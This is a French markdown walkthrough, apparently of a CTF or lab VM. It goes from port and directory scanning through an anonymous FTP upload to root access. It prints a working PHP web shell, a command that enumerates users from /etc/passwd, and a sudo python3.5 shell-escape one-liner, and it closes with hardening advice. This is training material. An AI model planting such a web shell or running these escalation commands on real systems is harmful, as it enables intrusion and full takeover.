````markdown
# Local

## 📌 Objectif
Ce projet consiste à découvrir, exploiter et escalader les privilèges sur une machine virtuelle vulnérable, en utilisant des outils de reconnaissance, d’analyse réseau et des techniques de post-exploitation.

---

## 🔎 Étapes de l'exploitation

### 1. Mise en réseau de la VM
- La machine virtuelle a été configurée en **mode pont** (bridge mode) sur VirtualBox, afin qu’elle soit sur le **même réseau local** que ma machine hôte.
- Cela permet de la détecter facilement via des outils de scan réseau.

---

### 2. Identification de l'adresse IP de la VM
- Utilisation de la commande `arp -a` pour lister les adresses IP des hôtes présents sur le réseau.
- Grâce à l'adresse MAC visible dans la configuration de la VM, j’ai pu **associer la bonne IP à la machine cible**.

---

### 3. Scan des ports avec Nmap
```bash
nmap <adresse_ip>
````

* Résultats :

  ```
  PORT   STATE SERVICE
  21/tcp open  ftp
  22/tcp open  ssh
  80/tcp open  http
  ```
* Trois ports sont ouverts : FTP, SSH et HTTP.

---

### 4. Exploration du service HTTP

* En visitant `http://<adresse_ip>` : aucune page web utile.
* J’ai donc lancé un scan de répertoires avec `dirb`.

### 5. Scan avec Dirb

```bash
dirb http://<adresse_ip>
```

* Découverte du dossier caché `/files/` qui contient des fichiers consultables publiquement.

---

### 6. Test d’upload sur le dossier `/files`

* Tentative d'upload via le protocole **FTP** (`ftp <adresse_ip>`)
* Envoi réussi d’un fichier `test.txt` → upload non sécurisé activé !

---

### 7. Tentative d’exploitation via Path Traversal

* J’ai tenté des attaques par **traversée de répertoires** (`../../`) pour remonter dans l’arborescence, sans succès (redirection automatique vers `/files/`).

---

### 8. Utilisation d’un Web Shell

* Upload d’un **webshell PHP** via FTP, permettant l’exécution de commandes depuis un navigateur.
* Exemple de code utilisé :

```php
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
```

* Accès à un terminal limité via :
  `http://<adresse_ip>/files/shell.php`

---

### 9. Enumération des utilisateurs

* Depuis le webshell :

```bash
awk -F: '($3 >= 1000) && ($1 != "nobody") {print $1}' /etc/passwd
```

* Résultat : `shrek`, `ftp`

---

### 10. Lecture d’un fichier sensible

Aprés ça j'ai liste le dossier /home et:

* Un fichier `important.txt` contenait :

  * La commande à exécuter : `/.runme.sh`
  * Le script contient un **hash MD5** du mot de passe de l’utilisateur `shrek`

---

### 11. Crack du mot de passe MD5

* Hash MD5 récupéré : `<valeur>`
* Cracké via un outil comme `https://md5decrypt.net/en/`
* Mot de passe obtenu : `youaresmart`

---

### 12. Connexion SSH à l’utilisateur `shrek`

```bash
ssh shrek@<adresse_ip>
# Mot de passe : youaresmart
```

---

### 13. Vérification des privilèges sudo

```bash
sudo -l
```

* Résultat :

  ```
  User shrek may run the following commands on ubuntu:
  (root) NOPASSWD: /usr/bin/python3.5
  ```

* Cela signifie que **l'utilisateur `shrek` peut exécuter Python 3.5 en tant que root sans mot de passe.**

---

### 14. Escalade de privilège via Python

#### 📜 Script utilisé :

```python
sudo /usr/bin/python3.5 -c 'import os; os.system("/bin/bash")'
```

* Résultat : Accès **root** obtenu 🎉

---

## 🧰 Outils utilisés

* `nmap` : scan de ports
* `arp` : identification IP via adresse MAC
* `ftp` : interaction avec le serveur FTP
* `dirb` : brute force sur les chemins d'URL
* `webshell PHP` : exécution de commande depuis le navigateur
* `cat`, `awk`, `bash`, `python` : post-exploitation
* `hashcat`, `crackstation` : crack de hash MD5

---

## ✅ Résultat final

* 🔓 Accès root obtenu via une **escalade de privilèges** à partir d’un simple accès FTP.
* ❗ Failles exploitées :

  * FTP sans mot de passe (anonymous)
  * Accès web non protégé au dossier `/files`
  * Possibilité d’exécuter un interpréteur Python avec sudo sans mot de passe

---

## ⚠️ Recommandations de sécurité

* Désactiver l’accès FTP anonyme
* Restreindre l'accès aux répertoires web publics
* Ne jamais permettre l'exécution de langages d'interprétation via sudo sans mot de passe
* Utiliser des méthodes de hachage sécurisées (ex. bcrypt, Argon2)

```

```
